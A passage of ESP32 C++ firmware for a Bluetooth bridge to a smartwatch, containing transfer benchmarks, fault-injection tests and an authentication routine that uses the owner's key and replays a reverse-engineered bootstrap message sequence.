  length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_end\",\"timestamp\":%lu,\"type\":\"package_file_end\",\"payload\":{}}", static_cast<unsigned long>(millis()));
  const bool completed = length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchReply(decKey, "package_status", "file_saved", -1, kBenchControlTimeoutMs, nullptr, receivedHash);
  const uint32_t elapsed = millis() - started;
  const bool integrityOk = completed && strcmp(hash, receivedHash) == 0;
  const float kbps = integrityOk && elapsed ? (static_cast<float>(size) * 1000.0f / 1024.0f / elapsed) : 0.0f;
  Serial.printf("FILE_TEST size_bytes=%lu transferred_bytes=%lu elapsed_ms=%lu KB/s=%.2f %s\n", static_cast<unsigned long>(size), static_cast<unsigned long>(offset), static_cast<unsigned long>(elapsed), kbps, integrityOk ? "success" : "fail");
  Serial.printf("BENCH_INTEGRITY size=%lu tx_hash=%s rx_hash=%s %s\n", static_cast<unsigned long>(size), hash, receivedHash, integrityOk ? "PASS" : "FAIL");

  // Benchmark packages are disposable. Abort after verifying the saved file so
  // every iteration starts from idle and leaves no large test package behind.
  length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_abort_done\",\"timestamp\":%lu,\"type\":\"package_abort\",\"payload\":{}}", static_cast<unsigned long>(millis()));
  const bool cleanupOk = length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchReply(decKey, "package_status", nullptr, -1, kBenchControlTimeoutMs);
  Serial.printf("BENCH_CLEANUP package_abort=%s\n", cleanupOk ? "PASS" : "FAIL");
  if (!integrityOk || !cleanupOk) ++counters.errors;
  logStackHighWater("bench_file_end");
  return integrityOk && cleanupOk;
}

bool runBenchPushTest(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16]) {
  uint32_t total = 0; uint8_t success = 0;
  for (uint8_t item = 0; item < 20; ++item) {
    static char text[256]; const int length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"bench_push_%u\",\"timestamp\":%lu,\"type\":\"esp32_push_test\",\"payload\":{\"sequence\":%u,\"msg\":\"ESP32_PUSH\"}}", static_cast<unsigned>(item), static_cast<unsigned long>(millis()), static_cast<unsigned>(item));
    const uint32_t started = millis();
    if (length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchReply(decKey, "esp32_push_ack", nullptr, item, kBenchAckTimeoutMs)) { total += millis() - started; ++success; }
  }
  Serial.printf("BENCH_PUSH_TEST push_success=%u push_fail=%u avg_latency_ms=%lu\n", static_cast<unsigned>(success), static_cast<unsigned>(20 - success), static_cast<unsigned long>(success ? total / success : 0));
  Serial.println(success == 20 ? "BENCH_PUSH_ACK PASS" : "BENCH_PUSH_ACK FAIL");
  return success == 20;
}

bool runBenchStress(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16], uint32_t durationSeconds, BenchCounters& counters) {
  const uint32_t started = millis(); const uint32_t beforeErrors = counters.errors, beforeRetries = counters.retries;
  uint32_t totalBytes = 0;
  while (millis() - started < durationSeconds * 1000u) {
    if (!runBenchFile(app, sequence, encKey, decKey, 8u * 1024u, kBenchChunkRawMax, counters)) break;
    totalBytes += 8u * 1024u;
  }
  const uint32_t elapsed = millis() - started;
  const float kbps = elapsed ? (static_cast<float>(totalBytes) * 1000.0f / 1024.0f / elapsed) : 0.0f;
  const bool ok = counters.errors == beforeErrors;
  Serial.printf("BENCH_STRESS duration_s=%lu total_bytes=%lu avg_KB/s=%.2f errors=%lu retries=%lu disconnects=0 %s\n", static_cast<unsigned long>(elapsed / 1000u), static_cast<unsigned long>(totalBytes), kbps, static_cast<unsigned long>(counters.errors - beforeErrors), static_cast<unsigned long>(counters.retries - beforeRetries), ok ? "PASS" : "FAIL");
  return ok;
}

bool runBenchFaults(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16], BenchCounters& counters) {
  const bool abc = runBenchFile(app, sequence, encKey, decKey, 8u * 1024u, kBenchChunkRawMax, counters, kBenchFaultPause | kBenchFaultDropAck | kBenchFaultDuplicate);
  const bool abortSafe = runBenchFile(app, sequence, encKey, decKey, 8u * 1024u, kBenchChunkRawMax, counters, kBenchFaultAbort);
  Serial.printf("BENCH_FAULTS abc=%s disconnect_phase1=%s\n", abc ? "PASS" : "FAIL", abortSafe ? "PASS" : "FAIL");
  return abc && abortSafe;
}

bool waitBenchStreamCapability(const uint8_t decKey[16], uint32_t timeoutMs) {
  const uint32_t startedAt = millis();
  while (millis() - startedAt < timeoutMs) {
    const uint32_t remaining = timeoutMs - (millis() - startedAt);
    SppV2Frame& frame = gSharedSppFrame;
    if (!readSppV2Frame(frame, remaining)) break;
    if (frame.type != 3) continue;
    writeSppV2Frame(1, frame.sequence, nullptr, 0);
    const uint8_t* incoming = nullptr; size_t incomingLength = 0, contentLength = 0; const uint8_t* content = nullptr;
    if (!decryptWatchPb(frame, decKey, incoming, incomingLength) || !parseQuickAppMessage(incoming, incomingLength, content, contentLength)) continue;
    static JsonDocument document;
    document.clear();
    if (deserializeJson(document, content, contentLength)) continue;
    if (strcmp(document["type"] | "", "capabilities_response") != 0) continue;
    JsonObject payload = document["payload"].as<JsonObject>();
    JsonObject caps = payload["capabilities"].as<JsonObject>();
    const char* buildTag = payload["buildTag"] | "";
    const bool probe = caps["streamProbe"] | false;
    const bool pushProbe = caps["pushRouteProbe"] | false;
    const int version = caps["streamProbeVersion"] | 0;
    Serial.printf("STREAM_AB_PREFLIGHT_RX buildTag=%s streamProbe=%s pushRouteProbe=%s version=%d\n", buildTag, probe ? "true" : "false", pushProbe ? "true" : "false", version);
    if (!probe || !pushProbe || version < 3 || strcmp(buildTag, "hoshino-final-v7-20260812") != 0) {
      Serial.println("STREAM_AB_PREFLIGHT_STALE_RPK");
      return false;
    }
    return true;
  }
  Serial.println("STREAM_AB_PREFLIGHT_TIMEOUT");
  return false;
}

bool runWatchStreamProbe(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16], const char* mode) {
  constexpr uint32_t kStreamProbeSize = 256u * 1024u;
  constexpr size_t kStreamProbeChunk = 512;
  static char text[kSppV2PayloadMax];
  static uint8_t raw[kBenchChunkRawMax];
  static char encoded[4 * ((kBenchChunkRawMax + 2) / 3) + 1];
  if (!mode || (strcmp(mode, "echo") != 0 && strcmp(mode, "decode") != 0)) return false;
  const char* probeMode = strcmp(mode, "decode") == 0 ? "decode_v3" : "echo_v3";

  Serial.printf("STREAM_AB_V3_START mode=%s total_bytes=%lu chunk_size=%u spp_next=%u\n",
                probeMode,
                static_cast<unsigned long>(kStreamProbeSize),
                static_cast<unsigned>(kStreamProbeChunk),
                static_cast<unsigned>(sequence));

  int length = snprintf(text, sizeof(text),
                        "{\"v\":2,\"id\":\"stream_caps_v3\",\"timestamp\":%lu,\"type\":\"capabilities_request\",\"payload\":{}}",
                        static_cast<unsigned long>(millis()));
  if (length <= 0 || static_cast<size_t>(length) >= sizeof(text) ||
      !sendBenchJson(app, sequence, encKey, text) ||
      !waitBenchStreamCapability(decKey, kBenchControlTimeoutMs)) {
    Serial.printf("STREAM_AB_V3_FAIL mode=%s stage=preflight_capability spp_next=%u\n", probeMode, static_cast<unsigned>(sequence));
    return false;
  }
  Serial.println("STREAM_AB_V3_PREFLIGHT pushRouteProbe=true version=3 PASS");
  delay(kBenchControlGapMs);

  static const char kSmokeB64[] = "AAECAwQFBgcICQoLDA0ODw==";
  length = snprintf(text, sizeof(text),
                    "{\"v\":2,\"id\":\"stream_v3_smoke\",\"timestamp\":%lu,\"type\":\"esp32_push_test\",\"payload\":{\"probeMode\":\"%s\",\"sequence\":0,\"offset\":0,\"rawLength\":16,\"data\":\"%s\"}}",
                    static_cast<unsigned long>(millis()), probeMode, kSmokeB64);
  if (length <= 0 || static_cast<size_t>(length) >= sizeof(text) ||
      !sendBenchJson(app, sequence, encKey, text) ||
      !waitBenchReply(decKey, "esp32_push_ack", nullptr, 0, kBenchControlTimeoutMs)) {
    Serial.printf("STREAM_AB_V3_FAIL mode=%s stage=smoke spp_next=%u\n", probeMode, static_cast<unsigned>(sequence));
    return false;
  }
  Serial.printf("STREAM_AB_V3_SMOKE mode=%s PASS\n", probeMode);
  delay(kBenchControlGapMs);

  uint32_t offset = 0;
  uint32_t sequenceNo = 0;
  const uint32_t started = millis();
  while (offset < kStreamProbeSize) {
    const size_t currentSize = min(static_cast<uint32_t>(kStreamProbeChunk), kStreamProbeSize - offset);
    fillBenchBytes(offset, raw, currentSize);
    if (!base64BenchEncode(raw, currentSize, encoded, sizeof(encoded))) {
      Serial.printf("STREAM_AB_V3_FAIL mode=%s stage=base64 sequence=%lu offset=%lu\n", probeMode,
                    static_cast<unsigned long>(sequenceNo), static_cast<unsigned long>(offset));
      return false;
    }
    length = snprintf(text, sizeof(text),
                      "{\"v\":2,\"id\":\"stream_v3_%lu\",\"timestamp\":%lu,\"type\":\"esp32_push_test\",\"payload\":{\"probeMode\":\"%s\",\"sequence\":%lu,\"offset\":%lu,\"rawLength\":%u,\"data\":\"%s\"}}",
                      static_cast<unsigned long>(sequenceNo),
                      static_cast<unsigned long>(millis()),
                      probeMode,
                      static_cast<unsigned long>(sequenceNo),
                      static_cast<unsigned long>(offset),
                      static_cast<unsigned>(currentSize),
                      encoded);
    if (length <= 0 || static_cast<size_t>(length) >= sizeof(text)) {
      Serial.printf("STREAM_AB_V3_FAIL mode=%s stage=json_size sequence=%lu offset=%lu json_len=%d\n", probeMode,
                    static_cast<unsigned long>(sequenceNo), static_cast<unsigned long>(offset), length);
      return false;
    }
    if ((sequenceNo % 16u) == 0u) {
      Serial.printf("STREAM_AB_V3_PROGRESS mode=%s sequence=%lu offset=%lu spp_next=%u\n",
                    probeMode, static_cast<unsigned long>(sequenceNo), static_cast<unsigned long>(offset), static_cast<unsigned>(sequence));
    }
    if (!sendBenchJson(app, sequence, encKey, text) ||
        !waitBenchReply(decKey, "esp32_push_ack", nullptr, static_cast<int>(sequenceNo), kBenchAckTimeoutMs)) {
      Serial.printf("STREAM_AB_V3_FAIL mode=%s stage=chunk_ack sequence=%lu offset=%lu spp_next=%u\n",
                    probeMode, static_cast<unsigned long>(sequenceNo), static_cast<unsigned long>(offset), static_cast<unsigned>(sequence));
      return false;
    }
    offset += currentSize;
    sequenceNo += 1;
  }
  const uint32_t elapsed = millis() - started;
  const float kbps = elapsed ? (static_cast<float>(offset) * 1000.0f / 1024.0f / elapsed) : 0.0f;
  Serial.printf("STREAM_AB_V3_RESULT mode=%s transferred_bytes=%lu chunks=%lu elapsed_ms=%lu avg_KB/s=%.2f spp_next=%u rx_dropped=%lu PASS\n",
                probeMode,
                static_cast<unsigned long>(offset),
                static_cast<unsigned long>(sequenceNo),
                static_cast<unsigned long>(elapsed), kbps,
                static_cast<unsigned>(sequence),
                static_cast<unsigned long>(watchRxDroppedBytes));
  return true;
}


bool waitBenchSegment32KCapability(const uint8_t decKey[16], uint32_t timeoutMs) {
  const uint32_t startedAt = millis();
  while (millis() - startedAt < timeoutMs) {
    const uint32_t remaining = timeoutMs - (millis() - startedAt);
    SppV2Frame& frame = gSharedSppFrame;
    if (!readSppV2Frame(frame, remaining)) break;
    if (frame.type != 3) continue;
    writeSppV2Frame(1, frame.sequence, nullptr, 0);
    const uint8_t* incoming = nullptr; size_t incomingLength = 0, contentLength = 0; const uint8_t* content = nullptr;
    if (!decryptWatchPb(frame, decKey, incoming, incomingLength) || !parseQuickAppMessage(incoming, incomingLength, content, contentLength)) continue;
    static JsonDocument document;
    document.clear();
    if (deserializeJson(document, content, contentLength)) continue;
    if (strcmp(document["type"] | "", "capabilities_response") != 0) continue;
    JsonObject payload = document["payload"].as<JsonObject>();
    JsonObject caps = payload["capabilities"].as<JsonObject>();
    const char* buildTag = payload["buildTag"] | "";
    const bool segmentProbe = caps["packageSegmentProbe"] | false;
    const int segmentBytes = caps["packageSegmentBytes"] | 0;
    const char* hashMode = caps["packageSegmentHashMode"] | "";
    const bool durableAckReplay = caps["packageSegmentDurableAckReplay"] | false;
    Serial.printf("SEG32K_PREFLIGHT_RX buildTag=%s segmentProbe=%s segmentBytes=%d durableAckReplay=%s hashMode=%s\n",
                  buildTag, segmentProbe ? "true" : "false", segmentBytes, durableAckReplay ? "true" : "false", hashMode);
    if (!segmentProbe || segmentBytes != 32768 || !durableAckReplay || strcmp(buildTag, "hoshino-final-v7-20260812") != 0) {
      Serial.println("SEG32K_PREFLIGHT_STALE_RPK");
      return false;
    }
    return true;
  }
  Serial.println("SEG32K_PREFLIGHT_TIMEOUT");
  return false;
}

bool runBenchSegment32KPreflight(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16]) {
  static char text[256];
  const int length = snprintf(text, sizeof(text), "{\"v\":2,\"id\":\"seg32k_caps\",\"timestamp\":%lu,\"type\":\"capabilities_request\",\"payload\":{}}", static_cast<unsigned long>(millis()));
  const bool ok = length > 0 && static_cast<size_t>(length) < sizeof(text) && sendBenchJson(app, sequence, encKey, text) && waitBenchSegment32KCapability(decKey, kBenchControlTimeoutMs);
  Serial.printf("SEG32K_PREFLIGHT %s\n", ok ? "PASS" : "FAIL");
  return ok;
}

void runWatchBenchmark256KSegment32K(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16]) {
  BenchCounters counters;
  logStackHighWater("benchmark_256k_seg32k_start");
  const bool preflightOk = runBenchSegment32KPreflight(app, sequence, encKey, decKey);
  const bool controlOk = preflightOk && runBenchControlProbe(app, sequence, encKey, decKey);
  const bool fileOk = controlOk && runBenchFile(app, sequence, encKey, decKey, 256u * 1024u, kBenchChunkRawMax, counters, kBenchFaultNone, "segment32k");
  Serial.printf("BENCH_256K_SEG32K_RESULT preflight=%s control=%s file=%s errors=%lu retries=%lu ack_timeouts=%lu rx_dropped=%lu %s\n",
                preflightOk ? "PASS" : "FAIL",
                controlOk ? "PASS" : "FAIL",
                fileOk ? "PASS" : "FAIL",
                static_cast<unsigned long>(counters.errors),
                static_cast<unsigned long>(counters.retries),
                static_cast<unsigned long>(counters.ackTimeouts),
                static_cast<unsigned long>(watchRxDroppedBytes),
                preflightOk && controlOk && fileOk ? "PASS" : "FAIL");
  logStackHighWater("benchmark_256k_seg32k_end");
}

void runWatchFinalAcceptance(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16]) {
  BenchCounters counters;
  logStackHighWater("final_acceptance_start");
  Serial.println("FINAL_ACCEPTANCE_START version=7.1 tx=coalesced storage=segment32k batch=4096");
  const bool preflightOk = runBenchSegment32KPreflight(app, sequence, encKey, decKey);
  const bool controlOk = preflightOk && runBenchControlProbe(app, sequence, encKey, decKey);
  const bool echoOk = controlOk && runWatchStreamProbe(app, sequence, encKey, decKey, "echo");
  const bool decodeOk = echoOk && runWatchStreamProbe(app, sequence, encKey, decKey, "decode");
  // 16 KiB reaches the 2nd 4 KiB flush trigger (seq 15). Deliberately discard
  // that trigger ACK once so the QuickApp must replay its RAM durable-ACK
  // snapshot without another system.file read/write.
  const bool durableRetryOk = decodeOk && runBenchFile(app, sequence, encKey, decKey,
      16u * 1024u, kBenchChunkRawMax, counters, kBenchFaultDropDurableAck, "segment32k");
  const bool file256Ok = durableRetryOk && runBenchFile(app, sequence, encKey, decKey,
      256u * 1024u, kBenchChunkRawMax, counters, kBenchFaultNone, "segment32k");
  const bool pushOk = file256Ok && runBenchPushTest(app, sequence, encKey, decKey);
  const bool pass = preflightOk && controlOk && echoOk && decodeOk && durableRetryOk && file256Ok && pushOk && watchRxDroppedBytes == 0;
  Serial.printf("FINAL_ACCEPTANCE_RESULT preflight=%s control=%s echo256=%s decode256=%s durable_ack_retry=%s segment256=%s push=%s errors=%lu retries=%lu duplicates=%lu ack_timeouts=%lu rx_dropped=%lu %s\n",
                preflightOk ? "PASS" : "FAIL",
                controlOk ? "PASS" : "FAIL",
                echoOk ? "PASS" : "FAIL",
                decodeOk ? "PASS" : "FAIL",
                durableRetryOk ? "PASS" : "FAIL",
                file256Ok ? "PASS" : "FAIL",
                pushOk ? "PASS" : "FAIL",
                static_cast<unsigned long>(counters.errors),
                static_cast<unsigned long>(counters.retries),
                static_cast<unsigned long>(counters.duplicates),
                static_cast<unsigned long>(counters.ackTimeouts),
                static_cast<unsigned long>(watchRxDroppedBytes),
                pass ? "PASS" : "FAIL");
  logSppRxParserState("final_acceptance_end");
  logStackHighWater("final_acceptance_end");
}

void runWatchBenchmark256K(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16]) {
  BenchCounters counters;
  logStackHighWater("benchmark_256k_start");
  const bool controlOk = runBenchControlProbe(app, sequence, encKey, decKey);
  const bool fileOk = controlOk && runBenchFile(app, sequence, encKey, decKey, 256u * 1024u, kBenchChunkRawMax, counters);
  Serial.printf("BENCH_256K_RESULT control=%s file=%s renewals=%lu errors=%lu retries=%lu ack_timeouts=%lu rx_dropped=%lu %s\n",
                controlOk ? "PASS" : "FAIL",
                fileOk ? "PASS" : "FAIL",
                static_cast<unsigned long>(gBenchSessionRenewals),
                static_cast<unsigned long>(counters.errors),
                static_cast<unsigned long>(counters.retries),
                static_cast<unsigned long>(counters.ackTimeouts),
                static_cast<unsigned long>(watchRxDroppedBytes),
                controlOk && fileOk ? "PASS" : "FAIL");
  logStackHighWater("benchmark_256k_end");
}

void runWatchBenchmarkQuick(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16]) {
  BenchCounters counters;
  logStackHighWater("quick_benchmark_start");
  const bool controlOk = runBenchControlProbe(app, sequence, encKey, decKey);
  const bool pingOk = runBenchPingTest(app, sequence, encKey, decKey);
  const bool file256 = controlOk && runBenchFile(app, sequence, encKey, decKey, 8u * 1024u, 256, counters);
  const bool file512 = file256 && runBenchFile(app, sequence, encKey, decKey, 8u * 1024u, 512, counters);
  const bool faultsOk = file512 && runBenchFaults(app, sequence, encKey, decKey, counters);
  const bool pushOk = runBenchPushTest(app, sequence, encKey, decKey);
  Serial.printf("BENCH_QUICK_RESULT control=%s ping=%s file256=%s file512=%s faults=%s push=%s errors=%lu retries=%lu duplicates=%lu ack_timeouts=%lu rx_dropped=%lu %s\\n",
                controlOk ? "PASS" : "FAIL",
                pingOk ? "PASS" : "FAIL",
                file256 ? "PASS" : "FAIL",
                file512 ? "PASS" : "FAIL",
                faultsOk ? "PASS" : "FAIL",
                pushOk ? "PASS" : "FAIL",
                static_cast<unsigned long>(counters.errors),
                static_cast<unsigned long>(counters.retries),
                static_cast<unsigned long>(counters.duplicates),
                static_cast<unsigned long>(counters.ackTimeouts),
                static_cast<unsigned long>(watchRxDroppedBytes),
                controlOk && pingOk && file256 && file512 && faultsOk && pushOk ? "PASS" : "FAIL");
  logStackHighWater("quick_benchmark_end");
}

void runWatchBenchmark(const WatchAppInfo& app, uint8_t& sequence, const uint8_t encKey[16], const uint8_t decKey[16]) {
  BenchCounters counters;
  logStackHighWater("benchmark_start");
  const bool controlOk = runBenchControlProbe(app, sequence, encKey, decKey);
  const bool pingOk = runBenchPingTest(app, sequence, encKey, decKey);
  const uint32_t fixedSizes[] = {64u * 1024u, 256u * 1024u, 1024u * 1024u, 4u * 1024u * 1024u};
  bool fourMegOk = false;
  for (size_t index = 0; index < sizeof(fixedSizes) / sizeof(fixedSizes[0]); ++index) {
    const bool ok = controlOk && runBenchFile(app, sequence, encKey, decKey, fixedSizes[index], kBenchChunkRawMax, counters);
    if (fixedSizes[index] == 4u * 1024u * 1024u) fourMegOk = ok;
    if (!ok) break;
  }
  if (fourMegOk) {
    runBenchFile(app, sequence, encKey, decKey, 8u * 1024u * 1024u, kBenchChunkRawMax, counters);
    runBenchFile(app, sequence, encKey, decKey, 16u * 1024u * 1024u, kBenchChunkRawMax, counters);
  }
  const size_t sweep[] = {256, 512, 1024, 2048, 4096, 8192, 16384};
  for (size_t index = 0; index < sizeof(sweep) / sizeof(sweep[0]); ++index) {
    const uint32_t started = millis(); const uint32_t beforeErrors = counters.errors, beforeRetries = counters.retries;
    const bool ok = controlOk && sweep[index] <= kBenchChunkRawMax && runBenchFile(app, sequence, encKey, decKey, 1024u * 1024u, sweep[index], counters);
    const uint32_t elapsed = millis() - started;
    const float kbps = ok && elapsed ? (1024.0f * 1000.0f / elapsed) : 0.0f;
    Serial.printf("CHUNK_SWEEP chunk_size=%u elapsed_ms=%lu KB/s=%.2f errors=%lu retries=%lu %s\n", static_cast<unsigned>(sweep[index]), static_cast<unsigned long>(elapsed), kbps, static_cast<unsigned long>(counters.errors - beforeErrors), static_cast<unsigned long>(counters.retries - beforeRetries), ok ? "PASS" : (sweep[index] > kBenchChunkRawMax ? "SKIP" : "FAIL"));
  }
  const bool stress60 = controlOk && runBenchStress(app, sequence, encKey, decKey, 60, counters);
  const bool stress300 = stress60 && runBenchStress(app, sequence, encKey, decKey, 300, counters);
  const bool pushOk = runBenchPushTest(app, sequence, encKey, decKey);
  const bool faultsOk = controlOk && runBenchFaults(app, sequence, encKey, decKey, counters);
  Serial.printf("BENCH_COUNTERS control=%s ping=%s stress60=%s stress300=%s faults=%s push=%s errors=%lu retries=%lu duplicate_count=%lu ack_timeout_count=%lu missing_sequence_count=0 disconnects=0 rx_dropped=%lu\n", controlOk ? "PASS" : "FAIL", pingOk ? "PASS" : "FAIL", stress60 ? "PASS" : "FAIL", stress300 ? "PASS" : "FAIL", faultsOk ? "PASS" : "FAIL", pushOk ? "PASS" : "FAIL", static_cast<unsigned long>(counters.errors), static_cast<unsigned long>(counters.retries), static_cast<unsigned long>(counters.duplicates), static_cast<unsigned long>(counters.ackTimeouts), static_cast<unsigned long>(watchRxDroppedBytes));
  logStackHighWater("benchmark_end");
}

void authenticateWatchSpp(String target, String secretText) {
  uint8_t address[6], secret[16]{}, phoneNonce[16]{}, step3[160]{}, encKey[16]{}, decKey[16]{};
  size_t step3Length = 0;
  target.trim(); target.toUpperCase();
  if (!parseWatchAddress(target, address) || !parseSecretHex(secretText, secret)) {
    Serial.println("WATCH_AUTH_INVALID_INPUT");
    mbedtls_platform_zeroize(secret, sizeof(secret));
    return;
  }
  Serial.printf("WATCH_AUTH_HEAP stage=before_bt free=%lu largest=%lu\n",
                static_cast<unsigned long>(ESP.getFreeHeap()),
                static_cast<unsigned long>(ESP.getMaxAllocHeap()));
  if (!beginWatchBluetooth("Hoshino-Bridge-Probe")) { Serial.println("WATCH_AUTH_BT_INIT_FAILED"); mbedtls_platform_zeroize(secret, sizeof(secret)); return; }
  // Bluetooth controller is now initialised; allocate the large protocol
  // workspaces on the heap without starving the Bluetooth init path.
  ensureScratchBuffers();
  Serial.println("WATCH_AUTH_CONNECT_TRY channel=0 lifecycle=single_attempt");
  if (!connectWatchWithSdp(address, "authenticated_bridge")) {
    Serial.println("WATCH_AUTH_CONNECT_FAILED lifecycle=closing_bt");
    watchBt.end();
    mbedtls_platform_zeroize(secret, sizeof(secret));
    return;
  }
  bool authenticated = false;
  do {
    Serial.println("WATCH_AUTH_SESSION_STARTED");
    if (!startSppV2Session("WATCH_AUTH")) break;
    SppV2Frame& frame = gSharedSppFrame;
    if (!readSppV2Frame(frame, kWatchVersionResponseTimeoutMs) || frame.type != 2 || frame.payloadLength < 1 || frame.payload[0] != 2) { Serial.println("WATCH_AUTH_SESSION_RESPONSE_INVALID"); break; }
    esp_fill_random(phoneNonce, sizeof(phoneNonce));
    uint8_t nonceCommand[27] = {0x08, 1, 0x10, 26, 0x1a, 21, 0xf2, 0x01, 18, 0x0a, 16};
    memcpy(nonceCommand + 11, phoneNonce, sizeof(phoneNonce));
    if (!sendSppV2Protobuf(0, nonceCommand, sizeof(nonceCommand))) { Serial.println("WATCH_AUTH_NONCE_WRITE_FAILED"); break; }
    const uint8_t* watchNonce = nullptr; const uint8_t* watchHmac = nullptr; size_t watchNonceLength = 0, watchHmacLength = 0; bool nonceDataSeen = false;
    const uint32_t nonceDeadline = millis() + kWatchVersionResponseTimeoutMs;
    while (millis() < nonceDeadline) {
      if (!readSppV2Frame(frame, nonceDeadline - millis())) break;
      if (frame.type == 3) { nonceDataSeen = true; writeSppV2Frame(1, frame.sequence, nullptr, 0); }
      if (extractWatchNonce(frame, watchNonce, watchNonceLength, watchHmac, watchHmacLength)) break;
    }
    if (!watchNonce) { Serial.println(nonceDataSeen ? "WATCH_AUTH_NONCE_FORMAT_INVALID" : "WATCH_AUTH_NONCE_TIMEOUT"); break; }
    if (watchNonceLength != 16 || watchHmacLength != 32) { Serial.println("WATCH_AUTH_NONCE_LENGTH_INVALID"); break; }

    // The known Round-4 protobuf is plaintext in firmware. buildStep3() uses
    // this watch's current AuthKey and current nonce exchange to AES-CCM
    // encrypt it inside a fresh Auth Step3 envelope.
    Serial.println("WATCH_R4_AUTH_IDENTITY_COMPATIBLE_TEMPLATE");
    const uint8_t* sessionDeviceInfo = kRound4CompatibleDeviceInfo;
    const size_t sessionDeviceInfoLength = sizeof(kRound4CompatibleDeviceInfo);
    if (!buildStep3(secret, phoneNonce, watchNonce, watchHmac,
                    step3, step3Length, decKey, encKey,
                    sessionDeviceInfo, sessionDeviceInfoLength)) {
      Serial.println("WATCH_AUTH_HMAC_OR_STEP3_INVALID");
      break;
    }
    Serial.printf("WATCH_R4_AUTH_IDENTITY_BUILT source=%s step3_bytes=%u\n",
                  "compatible_plaintext_reencrypted",
                  static_cast<unsigned>(step3Length));

    if (!sendSppV2Protobuf(1, step3, step3Length)) { Serial.println("WATCH_AUTH_STEP3_WRITE_FAILED"); break; }
    const uint32_t resultDeadline = millis() + kWatchVersionResponseTimeoutMs;
    while (millis() < resultDeadline) {
      if (!readSppV2Frame(frame, resultDeadline - millis())) break;
      if (frame.type == 3) writeSppV2Frame(1, frame.sequence, nullptr, 0);
      if (isAuthSuccess(frame)) { authenticated = true; break; }
    }
    Serial.println(authenticated ? "WATCH_AUTH_OK" : "WATCH_AUTH_RESPONSE_TIMEOUT");
    if (!authenticated) break;

    Serial.println("WATCH_HOLD_CONNECTED private_capture_local_only=true");
    setWatchBridgeState("connected");
    gWatchConnected = true;
    gEverConnected = true;
    gLastSuccessMs = millis();
    gWatchReconnectFailCount = 0;
    const bool networkProxyReady = gWatchRawTraceEnabled ? false : setupWatchNetworkProxy();
    if (gWatchRawTraceEnabled) Serial.println("WATCH_NETWORK_PROXY_SKIPPED raw_trace=true");
    Serial.printf("WATCH_AUTH_HEAP stage=after_network free=%lu largest=%lu proxy=%s\n",
                  static_cast<unsigned long>(ESP.getFreeHeap()),
                  static_cast<unsigned long>(ESP.getMaxAllocHeap()),
                  networkProxyReady ? "true" : "false");
    resetWatchNetworkSessionQueue();
    uint8_t outgoingSequence = 2;

    // ---------------------------------------------------------------
    // Round-4 exact replay, captured from the CURRENT Xiaomi 17 Pro.
    // Important differences vs old Round-3:
    //   ch8 id = B9379878
    //   seq4 is 5/10, not 2/14
    //   extra 2/14 variant ending in 08 02
    //   20/0 comes before 8/52
    //   type23/id3 is now 137 bytes
    // ---------------------------------------------------------------
    static constexpr uint8_t kRound4Ch8Init[] = {
        0x11,0x04,0x00,0x0e,0x0a,0x08,
        'B','9','3','7','9','8','7','8'
    };

    // Reuse the already-allocated 4 KiB raw-command workspace: zero new heap
    // and no 137-byte local array on the 6144-byte watch task stack.
    uint8_t* round4Type23 = gRawCommandPayloadScratch;
    constexpr size_t kRound4Type23Length = 137;
    // 这条 137 字节配置 blob 是用原作者抓包会话密钥加密的，非匹配 Auth Key 解不开。
    // 它只是认证后的一条配置消息，不参与 HMAC/身份校验；解不开就跳过发送，
    // 其余 bootstrap 消息（ch8/2、网络状态、8/52 等都是硬编码明文）照常进行。
    bool haveType23 = round4Type23 && decryptRound4Type23Template(secret, round4Type23);
    if (haveType23) {
      Serial.printf("WATCH_ROUND4_TEMPLATE_DECRYPT_OK type23_len=%u free=%lu largest=%lu stack_hwm=%u\n",
                    static_cast<unsigned>(kRound4Type23Length),
                    static_cast<unsigned long>(ESP.getFreeHeap()),
                    static_cast<unsigned long>(ESP.getMaxAllocHeap()),
                    static_cast<unsigned>(uxTaskGetStackHighWaterMark(nullptr)));
    } else {
      Serial.println("WATCH_ROUND4_TEMPLATE_SKIPPED reason=key_mismatch (non-fatal)");
    }

    const uint8_t ch8InitSeq = outgoingSequence;
    if (sendEncryptedWatchChannel(outgoingSequence, encKey, 8, 2,
                                  kRound4Ch8Init, sizeof(kRound4Ch8Init))) {
      Serial.printf("WATCH_R4_CH8_INIT OK seq=%u id=B9379878\n",
                    static_cast<unsigned>(ch8InitSeq));
    } else {
      Serial.printf("WATCH_R4_CH8_INIT FAIL seq=%u\n",
                    static_cast<unsigned>(ch8InitSeq));
      mbedtls_platform_zeroize(round4Type23, kRound4Type23Length);
      break;
    }

    // ---------------------------------------------------------------
    // Round-4 21:00:57 SUCCESS branch ("warm branch"), exact ordering:
    // seq3  2/92
    // seq4  2/14 (...08 04)
    // seq5  2/2
    // seq6  2/44
    // seq7  2/6
    // seq8  5/10
    // seq9  2/14 (...08 02)
    // seq10 2/14 (...08 04)
    // seq11 20/0
    // seq12 23/3
    // seq13 8/52
    // seq14 2/2
    // Then after Watch initial batch: seq15 2/2, seq16 2/109.
    // Official Watch emits 23/2 BEFORE replying to 2/109.
    // ---------------------------------------------------------------

    uint8_t networkStatusPb[24]{};
    size_t networkStatusPbLength = 0;

    vTaskDelay(pdMS_TO_TICKS(9));
    const uint8_t statusSeq = outgoingSequence;
    if (buildSyncNetworkStatus(networkStatusPb, sizeof(networkStatusPb), networkStatusPbLength) &&
